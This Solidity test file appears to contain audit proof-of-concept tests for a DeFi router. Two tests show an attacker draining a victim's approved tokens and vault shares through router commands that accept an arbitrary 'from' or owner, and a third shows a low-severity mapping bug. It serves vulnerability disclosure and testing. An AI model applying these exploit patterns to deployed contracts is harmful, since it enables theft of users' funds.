// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "./BaseA.sol";

contract RouterA is BaseA {
    VaultRouter router;
    TokA tok;

    function setUp() public {
        router = _router();
        tok = new TokA("TOK", 18);
    }

    /// A-01: any caller can move tokens that a victim approved to the router (PULL_TOKEN_FROM / PUSH_TOKEN_FROM
    /// accept an arbitrary `from`).
    function test_A01_pullTokenFrom_steals_victim_allowance() public {
        tok.mint(alice, 100e18);
        vm.prank(alice);
        tok.approve(address(router), type(uint256).max); // alice approves the router to use it later

        Command[] memory c = new Command[](2);
        c[0] = Command(Commands.PULL_TOKEN_FROM, abi.encode(address(tok), alice, uint256(60e18)));
        c[1] = Command(Commands.PUSH_TOKEN, abi.encode(address(tok), attacker, uint256(60e18)));
        vm.prank(attacker);
        router.execute(c);
        assertEq(tok.balanceOf(attacker), 60e18);

        Command[] memory d = new Command[](1);
        d[0] = Command(Commands.PUSH_TOKEN_FROM, abi.encode(address(tok), alice, attacker, uint256(40e18)));
        vm.prank(attacker);
        router.execute(d);
        assertEq(tok.balanceOf(attacker), 100e18);
        assertEq(tok.balanceOf(alice), 0);
    }

    /// A-02: any caller can redeem / withdraw a victim's vault shares that were approved to the router
    /// (ERC4626_VAULT_REDEEM / ERC4626_VAULT_WITHDRAW accept an arbitrary `owner`).
    function test_A02_vaultRedeem_steals_victim_shares() public {
        MiniAave pool = new MiniAave();
        (Vault v, ) = _aaveVault(tok, pool);
        uint256 sh = _deposit(address(v), tok, alice, 100e18);
        vm.prank(alice);
        v.approve(address(router), type(uint256).max); // needed for router-based exits

        Command[] memory c = new Command[](1);
        c[0] = Command(Commands.ERC4626_VAULT_REDEEM, abi.encode(address(v), sh / 2, attacker, alice));
        vm.prank(attacker);
        router.execute(c);

        Command[] memory d = new Command[](1);
        d[0] = Command(Commands.ERC4626_VAULT_WITHDRAW, abi.encode(address(v), uint256(40e18), attacker, alice));
        vm.prank(attacker);
        router.execute(d);

        // attacker received alice's assets (minus 1% default withdrawal fee only if a receiver is set: none here)
        assertEq(tok.balanceOf(attacker), 90e18);
        assertEq(v.balanceOf(alice), sh - sh / 2 - 40e18);
    }

    /// seen-low: PULL_TOKEN is matched with `action ==` instead of `actionToExecute ==`, so a PULL_TOKEN using an
    /// input mapping is rejected as InvalidCommand while every other command accepts mappings.
    function test_A_lowPullTokenMappingRejected() public {
        tok.mint(alice, 10e18);
        vm.prank(alice);
        tok.approve(address(router), 10e18);
        uint256 action = uint256(Commands.PULL_TOKEN) | (uint256(1) << 32); // map amount from stack slot 1
        Command[] memory c = new Command[](1);
        c[0] = Command(action, abi.encode(address(tok), uint256(1e18)));
        vm.prank(alice);
        vm.expectRevert(abi.encodeWithSignature("InvalidCommand(uint256)", action));
        router.execute(c);
    }
}
